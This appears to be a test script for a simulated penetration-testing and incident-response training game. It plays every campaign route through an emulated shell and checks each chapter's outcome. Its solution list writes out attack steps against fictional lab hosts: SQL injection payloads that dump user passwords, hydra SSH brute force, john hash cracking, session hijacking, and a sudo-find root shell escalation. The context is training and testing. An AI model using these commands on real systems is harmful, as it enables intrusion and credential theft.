/* Plays the whole campaign through the real shell, on both sides of every decision. */
import initSqlJs from '../node_modules/sql.js/dist/sql-wasm.js';
import fs from 'node:fs';
import { setSQL } from '../src/engine/web.js';
setSQL(
  await initSqlJs({
    wasmBinary: fs.readFileSync(new URL('../node_modules/sql.js/dist/sql-wasm.wasm', import.meta.url)),
  }),
);
const { newWorld } = await import('../src/engine/kit.js');
const { Shell } = await import('../src/engine/shell.js');
const { Progress } = await import('../src/missions/state.js');
const { runQuery } = await import('../src/engine/siem.js');
const { strip } = await import('../src/engine/util.js');
const { newCase, packHome, archivePass } = await import('../src/campaign/case.js');
const { CHAPTERS, EVIDENCE, verdict } = await import('../src/campaign/chapters.js');
const { NinthNight } = await import('../src/campaign/night.js');
const { progressOf, GOALS, goalOf } = await import('../src/missions/difficulty.js');
const { MISSIONS } = await import('../src/missions/missions.js');

let bad = 0;
const fail = (m) => {
  bad++;
  console.log('  FAIL ' + m);
};
const noGoal = MISSIONS.filter((m) => !m.goal && !GOALS[m.id]);
if (noGoal.length) fail('missions without an expert goal: ' + noGoal.map((m) => m.id).join(', '));
for (const m of MISSIONS) {
  const w = newWorld({ speed: 0.001 });
  m.build(w);
  if (/undefined/.test(goalOf(m))) fail(`${m.id}: goal has a hole`);
  w.dispose();
}
for (const m of MISSIONS)
  for (const i of GOALS[m.id]?.must || []) if (!m.steps[i]) fail(`${m.id}: must step ${i} does not exist`);

const SOL = (c, hold) => [
  [
    'cat ~/case/scope.txt',
    'nmap -sn 10.10.10.0/24',
    'nmap 10.10.10.77',
    'curl http://shop.tayri.lab/robots.txt',
    'curl http://shop.tayri.lab/backup/notes.txt',
    'echo 10.10.10.77 > ~/case/unknown.txt',
  ],
  [
    `curl -s "http://shop.tayri.lab/products?category=bags'"`,
    `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`,
    'cat ~/case/staff.txt',
    '@crack',
    '@admin',
  ],
  [
    'hydra -l deploy -P /usr/share/wordlists/common.txt ssh://web01',
    ['ssh deploy@web01', [c.facts.deployPw]],
    'grep "Accepted password for deploy" /var/log/auth.log',
    'sudo find . -maxdepth 0 -exec /bin/bash -p \\;',
    'ls /etc/cron.d',
    'cat /etc/cron.d/logrotate-2',
    'cat /root/.cache/.sync',
    'cat /root/.cache/id_sync',
  ],
  [
    'chmod 600 ~/case/id_sync',
    'ssh -i ~/case/id_sync mira@files01',
    'cat rota.txt',
    'ls -la /srv/share',
    'ls -la /srv/share/.stage',
    'cat /srv/share/.stage/note.txt',
    'grep "Accepted publickey for mira" /var/log/auth.log',
    'exit',
    'scp -i ~/case/id_sync mira@files01:/srv/share/.stage/orders-n8.enc ~/case/',
  ],
  [
    '?type:ssh_ok ip:203.0.113.66',
    '?type:ssh_ok user:mira | count by ip',
    '?ip:203.0.113.66 -user:deploy',
    '?type:beacon',
    'grep -r ecrane ~/tickets',
    'cat ~/tickets/*offboarding.txt',
  ],
  hold
    ? [
        'ssh ops@web01',
        'sudo usermod -L deploy',
        'sudo rm -f /etc/cron.d/logrotate-2',
        'exit',
        'ssh ops@files01',
        `sudo sed -i '/KEY-mira-sync/d' /home/mira/.ssh/authorized_keys`,
        'exit',
      ]
    : [],
  [
    'ssh ops@files01',
    ['ssh ecrane@10.10.10.77', [c.facts.supportPw]],
    'ls -la',
    'cat ~/.hush/log.txt',
    'cat ~/.hush/draft.txt',
    'exit',
    'exit',
    `openssl enc -d -aes-256-cbc -pbkdf2 -a -in ~/case/orders-n8.enc -pass pass:${archivePass(c)}`,
  ],
  [
    'ssh ops@web01',
    'sudo usermod -L deploy',
    `sudo sed -i '/usr.bin.find/d' /etc/sudoers`,
    'sudo userdel support',
    'sudo rm -f /etc/cron.d/logrotate-2',
    'exit',
    'ssh ops@files01',
    `sudo sed -i '/KEY-mira-sync/d' /home/mira/.ssh/authorized_keys`,
    'sudo rm -r /srv/share/.stage',
    'exit',
    'sudo isolate old01',
  ],
];

async function play({ implant, mira, hold }) {
  const c = await newCase();
  c.choices = {};
  const label = `implant=${implant} mira=${mira} hold=${hold}`;
  for (let i = 0; i < CHAPTERS.length; i++) {
    const ch = CHAPTERS[i](c),
      w = newWorld({ speed: 0.0005 }),
      r = ch.build(w),
      p = new Progress(w);
    const early = ch.steps.map((s) => !!s.check(p));
    if (early.some(Boolean))
      fail(`${label} ${ch.id}: step ${early.indexOf(true) + 1} is done before the player starts`);
    const sh = new Shell(w, w.hosts[r.entry.host], r.entry.user, {});
    let answers = [],
      last = '';
    const run = async (line) => {
      let o = '';
      await sh.exec(line, { out: (s) => (o += s), prompt: async () => answers.shift() ?? null, clear() {}, edit() {} });
      return (last = strip(o));
    };
    for (const s of SOL(c, hold)[i]) {
      if (Array.isArray(s)) {
        answers = [...s[1]];
        await run(s[0]);
      } else if (s[0] === '?') ch.onLogQuery?.(s.slice(1), runQuery(s.slice(1), w.events), p);
      else if (s === '@crack') {
        await run(
          `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users WHERE name='support' -- -"`,
        );
        await run(`echo "support:${last.match(/[a-f0-9]{32}/)[0]}" > ~/case/support.hash`);
        await run('john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt ~/case/support.hash');
      } else if (s === '@admin') {
        await run(`curl -s -i -d "user=support&pass=${c.facts.supportPw}" http://shop.tayri.lab/login`);
        await run(`curl -s -b "session=${last.match(/session=(\w+)/)[1]}" http://shop.tayri.lab/admin`);
      } else await run(s);
    }
    if (ch.live) {
      c.night = await new Promise((ok) => {
        const n = new NinthNight(w, r.net, c, { level: 'expert', onEnd: ok });
        w.data.night = n;
        n.start();
      });
      if (hold !== !c.night.lost.length) fail(`${label}: the night ended with lost=${c.night.lost}`);
      if (c.night.shopDown) fail(`${label}: shop counted as down`);
    }
    ch.finds.forEach((f) => {
      if (f.check(p) && !c.evidence.includes(f.id)) c.evidence.push(f.id);
    });
    ch.steps.forEach((s, k) => {
      if (!s.check(p) && !(ch.live && !hold && k < ch.steps.length - 1))
        fail(`${label} ${ch.id}: step ${k + 1} not done: ${s.do.slice(0, 60)}`);
    });
    if (!progressOf(ch, 'expert', (k) => !!ch.steps[k].check(p)).won) fail(`${label} ${ch.id}: not won on expert`);
    if (!goalOf(ch)) fail(`${ch.id}: no goal`);
    if (!ch.live) packHome(c, r.net.me, w.hosts[r.entry.host].users[r.entry.user].home);
    if (ch.choice) c.choices[ch.choice.id] = { implant, mira }[ch.choice.id];
    ch.after?.(c);
    w.dispose();
  }
  if (!c.home['case/unknown.txt']) fail(`${label}: the case folder did not survive`);
  const v = verdict(c, 'elias', ['vpn', 'reuse', 'draft']);
  if (v.ending !== (hold ? 'clean' : 'scarred')) fail(`${label}: ending ${v.ending}`);
  if (verdict(c, 'mira', ['key', 'relay', 'note']).ending !== 'wrong') fail(`${label}: Mira accepted`);
  const missing = Object.keys(EVIDENCE).filter((e) => !c.evidence.includes(e));
  console.log(
    `${label.padEnd(44)} night lost: ${(c.night.lost.join('+') || 'nothing').padEnd(10)} ending: ${v.ending.padEnd(8)} evidence ${c.evidence.length}/${Object.keys(EVIDENCE).length}${missing.length ? ' (not ' + missing.join(', ') + ')' : ''}`,
  );
}
for (const implant of ['pull', 'watch'])
  for (const mira of ['lock', 'call']) for (const hold of [true, false]) await play({ implant, mira, hold });
console.log(bad ? `\n${bad} problems` : '\nCampaign: every route plays to an ending');
process.exit(bad ? 1 : 0);
